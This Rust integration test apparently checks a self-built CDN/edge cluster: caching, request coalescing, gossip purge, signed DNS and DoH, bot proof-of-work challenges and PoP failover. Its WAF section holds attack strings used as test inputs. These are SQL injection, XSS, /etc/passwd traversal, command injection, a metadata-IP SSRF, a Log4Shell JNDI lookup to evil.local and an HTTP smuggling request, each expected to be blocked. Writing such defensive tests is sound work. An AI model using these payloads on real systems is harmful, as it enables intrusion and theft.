//! Full End-to-End Multi-PoP Attack Gauntlet, Coalescing, Gossip Purge,
//! Ed25519 DNSSEC/DoH, Workers Isolate, and Maglev Failover Verification.

use std::net::UdpSocket;
use std::sync::{Arc, Barrier};
use std::thread;
use std::time::Duration;

use aegis_ddos::{solve_challenge_pow, ShieldConfig};
use aegis_dns::{
    base64url_encode, build_query, decode_response, verify_response_rrsig, QTYPE_A, QTYPE_ANY,
    RCODE_NOERROR, RCODE_NXDOMAIN, RCODE_REFUSED,
};
use aegis_edge::cluster::{AegisCluster, ClusterConfig};
use aegis_edge::dashboard::DashboardServer;
use aegis_edge::http_client::{http_request, send_raw_http};
use aegis_tunnel::GossipOp;

#[test]
fn full_local_cloudflare_competitor_gauntlet() {
    let mut cfg = ClusterConfig::ephemeral();
    // Explicitly opt-in to simulated multi-IP headers for this multi-attacker test
    cfg.trust_client_ip_headers = true;
    let cluster = AegisCluster::start(cfg).expect("cluster boot");
    let dash = DashboardServer::spawn("127.0.0.1:0".parse().unwrap(), Arc::clone(&cluster))
        .expect("dashboard boot");
    let edge = cluster.edge_addr;

    // ---------------------------------------------------------------------
    // 1. Zero-Trust Origin Tunnel + Edge Cache MISS -> HIT -> 304 ETag
    // ---------------------------------------------------------------------
    let r1 = http_request(edge, "GET", "/api/catalog", &[("X-Force-PoP", "iad-01")], &[]).unwrap();
    assert_eq!(r1.status, 200);
    assert_eq!(r1.header("x-aegis-cache"), Some("MISS"));
    let etag = r1.header("etag").expect("etag header").to_string();

    let r2 = http_request(edge, "GET", "/api/catalog", &[("X-Force-PoP", "iad-01")], &[]).unwrap();
    assert_eq!(r2.status, 200);
    assert_eq!(r2.header("x-aegis-cache"), Some("HIT"));
    assert_eq!(r1.body, r2.body);

    let r304 = http_request(
        edge,
        "GET",
        "/api/catalog",
        &[("X-Force-PoP", "iad-01"), ("If-None-Match", &etag)],
        &[],
    )
    .unwrap();
    assert_eq!(r304.status, 304);
    assert_eq!(r304.header("x-aegis-cache"), Some("REVALIDATED"));

    // ---------------------------------------------------------------------
    // 2. Live Singleflight Coalescing over TCP (10 simultaneous cold misses -> 1 origin hit)
    // ---------------------------------------------------------------------
    let before_origin_hits = cluster.origin_hit_count();
    let barrier = Arc::new(Barrier::new(10));
    let mut handles = Vec::new();
    for _ in 0..10 {
        let b = Arc::clone(&barrier);
        handles.push(thread::spawn(move || {
            b.wait();
            http_request(edge, "GET", "/api/slow", &[("X-Force-PoP", "lhr-01")], &[]).unwrap()
        }));
    }
    let mut coalesced = 0usize;
    for h in handles {
        let r = h.join().unwrap();
        assert_eq!(r.status, 200);
        if r.header("x-aegis-cache") == Some("COALESCED-HIT") {
            coalesced += 1;
        }
    }
    assert_eq!(
        cluster.origin_hit_count() - before_origin_hits,
        1,
        "10 concurrent cold misses MUST coalesce into exactly 1 origin tunnel fetch"
    );
    assert_eq!(coalesced, 9);

    // ---------------------------------------------------------------------
    // 3. Authenticated Wegman-Carter M127 Gossip Global Purge + KV Sync
    // ---------------------------------------------------------------------
    cluster.broadcast_gossip(GossipOp::PurgeTag("catalog".into()));
    cluster.broadcast_gossip(GossipOp::KvPut {
        key: "canary:target".into(),
        value: b"v2".to_vec(),
    });
    thread::sleep(Duration::from_millis(100));

    // Cache must now MISS on iad-01!
    let r_after_purge = http_request(edge, "GET", "/api/catalog", &[("X-Force-PoP", "iad-01")], &[]).unwrap();
    assert_eq!(r_after_purge.header("x-aegis-cache"), Some("MISS"));

    // Aegis-Workers isolate reads synced KV key `canary:target = v2` and rewrites route!
    let r_canary = http_request(edge, "GET", "/edge/canary", &[("X-Force-PoP", "nrt-01")], &[]).unwrap();
    assert_eq!(r_canary.status, 200);
    assert_eq!(r_canary.header("x-canary-route"), Some("v2"));
    assert!(r_canary.body_text().contains("/api/v2/catalog"));

    // Zero-origin Workers isolate responder
    let r_hello = http_request(edge, "GET", "/edge/hello", &[("X-Force-PoP", "nrt-01")], &[]).unwrap();
    assert_eq!(r_hello.status, 200);
    assert!(r_hello.body_text().contains("aegis-workers"));

    // ---------------------------------------------------------------------
    // 4. Full Live Attack Gauntlet (OWASP + Smuggling + Custom DSL + Bot Challenge)
    // ---------------------------------------------------------------------
    let waf_attacks = [
        ("/u?id=1%20UN/**/ION%20SEL/**/ECT%20pass", "203.0.113.10"),
        ("/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "203.0.113.11"),
        ("/img/%252e%252e/%252e%252e/etc/passwd", "203.0.113.12"),
        ("/exec?h=1.1.1.1%3B%20cat%20/etc/passwd", "203.0.113.13"),
        ("/proxy?url=http://169.254.169.254/latest/meta-data/", "203.0.113.14"),
        ("/internal-admin/secrets", "203.0.113.15"), // Custom DSL CIDR rule!
    ];
    for (path, ip) in waf_attacks {
        let r = http_request(edge, "GET", path, &[("X-Aegis-Client-IP", ip)], &[]).unwrap();
        assert_eq!(r.status, 403, "attack {path} was not blocked (got {})", r.status);
        assert_eq!(r.header("x-aegis-waf"), Some("BLOCKED"));
    }

    // Log4Shell in User-Agent
    let r_jndi = http_request(
        edge,
        "GET",
        "/",
        &[
            ("User-Agent", "${jndi:ldap://evil.local/exploit}"),
            ("X-Aegis-Client-IP", "203.0.113.16"),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_jndi.status, 403);

    // HTTP Request Smuggling (CL.TE) rejected at strict parser before WAF/origin
    let r_smug = send_raw_http(
        edge,
        b"POST / HTTP/1.1\r\nHost: edge.aegis.local\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
        Duration::from_secs(2),
    )
    .unwrap();
    assert_eq!(r_smug.status, 400);

    // Malicious Bot receives stateless cryptographic PoW challenge:
    // raw unsolved replay MUST fail; solving PoW unlocks matching (ip, ua, host, path_class)!
    let r_bot = http_request(
        edge,
        "GET",
        "/api/catalog",
        &[
            ("User-Agent", "sqlmap/1.8"),
            ("X-Aegis-Client-IP", "203.0.113.88"),
            ("X-Force-PoP", "iad-01"),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_bot.status, 403);
    assert!(!r_bot.body_text().contains("Retry with header:"));
    let seed = r_bot.header("x-aegis-challenge").expect("challenge seed").to_string();

    // Unsolved challenge seed replay MUST be rejected (403)
    let raw_cookie = format!("__aegis_chk={seed}");
    let r_unsolved = http_request(
        edge,
        "GET",
        "/api/catalog",
        &[
            ("User-Agent", "sqlmap/1.8"),
            ("X-Aegis-Client-IP", "203.0.113.88"),
            ("X-Force-PoP", "iad-01"),
            ("Cookie", &raw_cookie),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_unsolved.status, 403, "raw unsolved challenge seed MUST be rejected");

    // Solving SHA-256 Proof-of-Work unlocks access on matching host + path-class
    let solved = solve_challenge_pow(&seed, ShieldConfig::default().challenge_pow_bits);
    let cookie = format!("__aegis_chk={solved}");
    let r_solved = http_request(
        edge,
        "GET",
        "/api/catalog",
        &[
            ("User-Agent", "sqlmap/1.8"),
            ("X-Aegis-Client-IP", "203.0.113.88"),
            ("X-Force-PoP", "iad-01"),
            ("Cookie", &cookie),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_solved.status, 200, "PoW-solved challenge cookie should unlock access");

    // Same solved cookie replayed on a DIFFERENT path class (api -> static `/`) MUST fail!
    let r_wrong_path = http_request(
        edge,
        "GET",
        "/",
        &[
            ("User-Agent", "sqlmap/1.8"),
            ("X-Aegis-Client-IP", "203.0.113.88"),
            ("X-Force-PoP", "iad-01"),
            ("Cookie", &cookie),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_wrong_path.status, 403, "cross-path-class replay MUST be rejected");

    // Same cookie replayed from a DIFFERENT IP MUST fail!
    let r_stolen = http_request(
        edge,
        "GET",
        "/api/catalog",
        &[
            ("User-Agent", "sqlmap/1.8"),
            ("X-Aegis-Client-IP", "203.0.113.89"),
            ("X-Force-PoP", "iad-01"),
            ("Cookie", &cookie),
        ],
        &[],
    )
    .unwrap();
    assert_eq!(r_stolen.status, 403, "stolen cookie from another IP MUST be rejected");

    // ---------------------------------------------------------------------
    // 5. Live UDP DNS + DoH + Ed25519 DNSSEC + ANY Refusal + NXDOMAIN Block
    // ---------------------------------------------------------------------
    let udp = UdpSocket::bind("127.0.0.1:0").unwrap();
    udp.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    let q_app = build_query(0x1001, "app.aegis.local", QTYPE_A, true);
    udp.send_to(&q_app, cluster.dns_addr).unwrap();
    let mut dbuf = [0u8; 1024];
    let (n, _) = udp.recv_from(&mut dbuf).unwrap();
    let dec = decode_response(&dbuf[..n]).unwrap();
    assert_eq!(dec.rcode, RCODE_NOERROR);
    // 3 healthy PoP A records + 1 Ed25519 RRSIG = 4 answers
    assert_eq!(dec.answers.len(), 4);
    assert!(verify_response_rrsig(&dbuf[..n], &cluster.dns_engine.verifying_key()).unwrap());

    // ANY query refused
    let q_any = build_query(0x1002, "app.aegis.local", QTYPE_ANY, false);
    udp.send_to(&q_any, cluster.dns_addr).unwrap();
    let (n2, _) = udp.recv_from(&mut dbuf).unwrap();
    assert_eq!(decode_response(&dbuf[..n2]).unwrap().rcode, RCODE_REFUSED);

    // Blocked tracker domain -> NXDOMAIN
    let q_bl = build_query(0x1003, "ads.tracker.evil.local", QTYPE_A, false);
    udp.send_to(&q_bl, cluster.dns_addr).unwrap();
    let (n3, _) = udp.recv_from(&mut dbuf).unwrap();
    assert_eq!(decode_response(&dbuf[..n3]).unwrap().rcode, RCODE_NXDOMAIN);

    // DoH POST & GET over Edge HTTP
    let doh_get = http_request(
        edge,
        "GET",
        &format!("/dns-query?dns={}", base64url_encode(&q_app)),
        &[],
        &[],
    )
    .unwrap();
    assert_eq!(doh_get.status, 200);
    assert!(verify_response_rrsig(&doh_get.body, &cluster.dns_engine.verifying_key()).unwrap());

    // ---------------------------------------------------------------------
    // 6. Live PoP Failover: Kill `iad-01`, verify Maglev + DNS instantly adapt!
    // ---------------------------------------------------------------------
    assert!(cluster.set_pop_healthy("iad-01", false));
    thread::sleep(Duration::from_millis(60));

    // Requests targeting `iad-01` seamlessly fail over to `lhr-01` or `nrt-01`!
    for i in 0..6 {
        let r = http_request(
            edge,
            "GET",
            "/api/catalog",
            &[("X-Force-PoP", "iad-01"), ("X-Flow-Key", &format!("fail-{i}"))],
            &[],
        )
        .unwrap();
        assert_eq!(r.status, 200);
        let pop_hdr = r.header("x-aegis-pop").unwrap_or("");
        assert!(!pop_hdr.starts_with("iad-01"), "killed PoP iad-01 should not serve traffic");
    }

    // DNS Anycast now returns ONLY 2 healthy PoPs (+ 1 RRSIG = 3 answers)!
    udp.send_to(&q_app, cluster.dns_addr).unwrap();
    let (n4, _) = udp.recv_from(&mut dbuf).unwrap();
    let dec4 = decode_response(&dbuf[..n4]).unwrap();
    assert_eq!(dec4.answers.len(), 3);
    assert!(verify_response_rrsig(&dbuf[..n4], &cluster.dns_engine.verifying_key()).unwrap());

    // Dashboard status API & embedded Baroque livery coat of arms check
    let dstat = http_request(dash.listen_addr, "GET", "/api/status", &[], &[]).unwrap();
    assert_eq!(dstat.status, 200);
    assert!(dstat.body_text().contains("\"waf_blocked\""));
    let dliv = http_request(dash.listen_addr, "GET", "/assets/livery.jpg", &[], &[]).unwrap();
    assert_eq!(dliv.status, 200);
    assert_eq!(dliv.header("content-type"), Some("image/jpeg"));
    assert!(dliv.body.len() > 10_000 && dliv.body[0] == 0xFF && dliv.body[1] == 0xD8);

    dash.stop();
    cluster.stop();
}
